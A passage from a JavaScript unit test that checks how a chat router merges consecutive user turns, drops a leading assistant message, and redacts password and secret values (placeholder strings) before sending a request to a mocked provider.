        ok: true,
        status: 200,
        json: async () => ({ content: [{ type: 'text', text: 'ok' }] })
      });
    }
  });
  await router.chat({
    provider: 'anthropic',
    messages: [
      { role: 'assistant', content: 'Stale intro' },
      { role: 'user', content: 'Turn 1' },
      { role: 'user', content: 'Turn 2 password="correct horse battery"' }
    ]
  });
  assert.equal(sentBody.messages.length, 1);
  assert.equal(sentBody.messages[0].role, 'user');
  assert.match(sentBody.messages[0].content, /^Turn 1\n\nTurn 2 password=\[REDACTED:SECRET\]$/);

  const redDouble = redactSensitive('cmd --flag password="correct horse battery" next=ok');
  assert.equal(redDouble, 'cmd --flag password=[REDACTED:SECRET] next=ok');
  const redSingle = redactSensitive("secret: 'multi word secret value' done");
  assert.equal(redSingle, 'secret: [REDACTED:SECRET] done');
});
